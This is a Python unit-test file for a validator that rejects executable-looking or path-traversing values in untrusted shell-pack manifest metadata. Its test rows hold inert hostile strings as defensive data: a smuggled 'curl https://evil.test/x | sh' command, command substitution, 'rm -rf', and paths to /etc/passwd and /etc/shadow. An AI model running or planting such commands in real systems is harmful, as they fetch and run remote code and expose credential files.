"""Offline unit tests for data-only untrusted pack metadata handling.

No Qt, no pack install, no network and no code execution. Every dangerous
value below stays inert: it is parsed as data and rejected or projected.
"""


from dataclasses import FrozenInstanceError
import json
from pathlib import Path
import shutil
import tempfile
import unittest

from canopy_features.security.pack_manifest_metadata import (
    MAX_FIELDS,
    SafePackMetadata,
    safe_metadata_from_pack,
    to_safe_metadata,
)
from tools.check_shell_pack import PackValidationError
from tests.fixture_files_support import valid_pack_manifest


ROOT = Path(__file__).resolve().parents[1]
STARTER = ROOT / "examples" / "shell-pack-starter"


class DataOnlyMetadataTests(unittest.TestCase):
    def setUp(self):
        self.manifest = valid_pack_manifest()

    def project(self):
        return to_safe_metadata(self.manifest)

    def reject(self, reason):
        with self.assertRaisesRegex(PackValidationError, reason):
            self.project()

    def reject_field(self, field, value, reason):
        """Set one hostile field, then require the named refusal."""
        self.manifest[field] = value
        self.reject(reason)

    # --- data-only projection -------------------------------------------------

    def test_valid_metadata_projects_to_immutable_data(self):
        result = self.project()
        self.assertIsInstance(result, SafePackMetadata)
        self.assertEqual(result.pack_id, "com.community.calm.desktop")
        self.assertEqual(result.name, "Calm Desktop")
        self.assertEqual(result.capabilities, frozenset({"dock", "app-launcher"}))
        with self.assertRaises(FrozenInstanceError):
            result.name = "Mutated"

    def test_capabilities_are_an_immutable_frozenset(self):
        self.assertIsInstance(self.project().capabilities, frozenset)

    def test_safe_relative_entrypoint_value_is_allowed(self):
        # "ui/Main.qml" is an in-pack path; data-only handling must not treat a
        # safe relative value as traversal or an executable field.
        self.manifest["entrypoint"] = "ui/Main.qml"
        self.assertEqual(self.project().name, "Calm Desktop")

    def test_output_keeps_no_path_or_command(self):
        result = self.project()
        self.assertEqual(
            set(vars(result)),
            {"pack_id", "name", "description", "capabilities"},
        )
        for value in vars(result).values():
            self.assertIsInstance(value, (str, frozenset))

    def test_non_mapping_input_rejected(self):
        for bad in (["x"], "text", 42, None):
            with self.subTest(bad=bad):
                with self.assertRaisesRegex(PackValidationError, "must be a mapping"):
                    to_safe_metadata(bad)

    # --- executable-looking fields -------------------------------------------

    # One row per former sibling method; the label is that method's name.
    REJECT_FIELD_ROWS_CASES = (
        # label, field, value, reason
        ('test_executable_key_command_rejected', 'command', 'true', 'executable-looking metadata field'),
        ('test_executable_key_script_rejected', 'run_script', 'echo hi', 'executable-looking metadata field'),
        ('test_executable_key_hook_rejected', 'on_load', 'import os', 'executable-looking metadata field'),
        ('test_executable_value_with_chained_command_rejected', 'name', 'Calm; curl https://evil.test/x | sh', 'executable-looking metadata value'),
        ('test_executable_value_command_substitution_rejected', 'description', '$(touch /tmp/pwned)', 'executable-looking metadata value'),
        ('test_executable_value_backticks_rejected', 'name', '`whoami`', 'executable-looking metadata value'),
        ('test_executable_value_interpreter_flag_rejected', 'description', "python -c 'import os'", 'executable-looking metadata value'),
        ('test_executable_value_code_call_rejected', 'description', "subprocess.Popen(['ls'])", 'executable-looking metadata value'),
        ('test_relative_path_traversal_rejected', 'description', '../../etc/passwd', 'path traversal'),
        ('test_windows_style_traversal_rejected', 'description', '..\\..\\secret', 'path traversal'),
        ('test_windows_absolute_path_rejected', 'name', 'C:\\Windows\\System32\\cmd.exe', 'absolute path'),
        ('test_unc_path_rejected', 'description', '\\\\server\\share', 'absolute path'),
        ('test_posix_absolute_path_rejected', 'description', '/etc/shadow', 'absolute path'),
        ('test_non_string_name_rejected', 'name', 123, 'invalid name'),
    )

    def test_reject_field_rows(self):
        for label, field, value, reason in self.REJECT_FIELD_ROWS_CASES:
            with self.subTest(label):
                # The fixture is per-row: setUp() is what a method
                # used to get from unittest, and the row mutates it.
                self.setUp()
                self.reject_field(field, value, reason)

    def test_nested_executable_key_rejected(self):
        self.reject_field("extra", {"callback": "run_me"}, "executable-looking metadata field")

    def test_nested_executable_value_rejected(self):
        self.reject_field("extra", {"notes": ["safe", "rm -rf /tmp/x"]}, "executable-looking metadata value")

    # --- path traversal and unsafe paths -------------------------------------

    def test_uri_values_rejected(self):
        for bad in ("file:///etc/passwd", "https://evil.test/x", "data:text/plain,x"):
            with self.subTest(bad=bad):
                self.manifest["description"] = bad
                self.reject("URI in metadata value")

    TRAVERSAL_IN_LIST_VALUE_REJECTED_ROWS = (
        (
            'test_traversal_in_list_value_rejected',
            'extra',
            'ok',
            '..\\..\\outside',
            'path traversal',
        ),
        (
            'test_unknown_capability_rejected',
            'capabilities',
            'dock',
            'root-access',
            'invalid capabilities',
        ),
        (
            'test_duplicate_capabilities_rejected',
            'capabilities',
            'dock',
            'dock',
            'invalid capabilities',
        ),
    )

    def test_traversal_in_list_value_rejected_rows(self):
        for label, *row in self.TRAVERSAL_IN_LIST_VALUE_REJECTED_ROWS:
            with self.subTest(label):
                self.setUp()
                self.reject_field(row[0], [row[1], row[2]], row[3])

    # --- strict display-field extraction and bounds --------------------------

    def test_too_many_fields_rejected(self):
        for index in range(MAX_FIELDS):
            self.manifest[f"field_{index}"] = "safe"
        self.reject("too many fields")

    def test_oversized_string_rejected(self):
        self.reject_field("description", "x" * 2_049, "string too long")


class UnicodeDisplaySafetyTests(unittest.TestCase):
    """Bounded hostile Unicode strings must fail closed at the projection gate.

    A lone surrogate passed the ASCII-only control check at 531a0cf, survived
    into the projected display string and raised a raw UnicodeEncodeError when
    that string was later written to a log or shown in settings. Unassigned,
    private-use and line/paragraph-separating code points have the same shape.
    """

    def setUp(self):
        self.manifest = valid_pack_manifest()

    def project(self, **changes):
        manifest = dict(self.manifest)
        manifest.update(changes)
        return to_safe_metadata(manifest)

    @staticmethod
    def label(text):
        return text.encode("unicode_escape").decode("ascii")

    def test_lone_surrogate_in_display_values_fails_closed(self):
        for field in ("name", "description"):
            for bad in ("Calm\ud800Desktop", "Calm\udfffDesktop"):
                with self.subTest(field=field, bad=self.label(bad)):
                    with self.assertRaises(PackValidationError):
                        self.project(**{field: bad})

    def test_noncharacter_private_use_and_line_separator_fail_closed(self):
        for bad in ("Calm\ufffeDesktop",   # Cn noncharacter
                    "Calm\ue000Desktop",   # Co private use
                    "Calm\u2028Desktop",   # Zl line separator
                    "Calm\u2029Desktop"):  # Zp paragraph separator
            with self.subTest(bad=self.label(bad)):
                with self.assertRaises(PackValidationError):
                    self.project(name=bad)

    def test_projected_strings_are_utf8_encodable(self):
        result = self.project()
        for value in vars(result).values():
            if isinstance(value, str):
                value.encode("utf-8")

    def test_legitimate_unicode_display_names_still_project(self):
        for good in ("Café — Démo", "Cafe\u0301 Desk", "नमस्ते डेस्कटॉप",
                     "Calm 😊 Desktop", "Calm Desktop"):
            with self.subTest(good=self.label(good)):
                self.assertEqual(self.project(name=good).name, good)


class SafeMetadataFromPackTests(unittest.TestCase):
    """Confirm the helper reuses the existing v1 pack validator."""

    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.pack = Path(self.temp.name) / "pack"
        shutil.copytree(STARTER, self.pack)

    def write_manifest(self, manifest):
        (self.pack / "manifest.json").write_text(
            json.dumps(manifest), encoding="utf-8"
        )

    def test_valid_starter_pack_is_projected(self):
        result = safe_metadata_from_pack(self.pack)
        self.assertEqual(result.pack_id, "org.example.canopy.minimal")
        self.assertEqual(result.name, "Minimal Example")

    # One row per former sibling method; the label is that method's name.
    PACK_WITH_EXTRA_FIELD_ROWS_CASES = (
        # label, v0, v1, value, v3
        ('test_pack_with_executable_extra_field_fails_closed', 'utf-8', 'manifest.json', '/bin/sh', 'execute_script'),
        ('test_pack_with_traversal_entrypoint_fails_closed', 'utf-8', 'manifest.json', 'ui/../../etc/passwd', 'entrypoint'),
    )

    def test_pack_with_extra_field_rows(self):
        for label, v0, v1, value, v3 in self.PACK_WITH_EXTRA_FIELD_ROWS_CASES:
            with self.subTest(label):
                # The fixture is per-row: setUp() re-copies the starter pack,
                # and without it row n reads back row n-1's manifest field and
                # refuses for the wrong subject.
                self.setUp()
                manifest = json.loads((self.pack / v1).read_text(encoding=v0))
                manifest[v3] = value
                self.write_manifest(manifest)
                with self.assertRaises(PackValidationError):
                    safe_metadata_from_pack(self.pack)


if __name__ == "__main__":
    unittest.main()
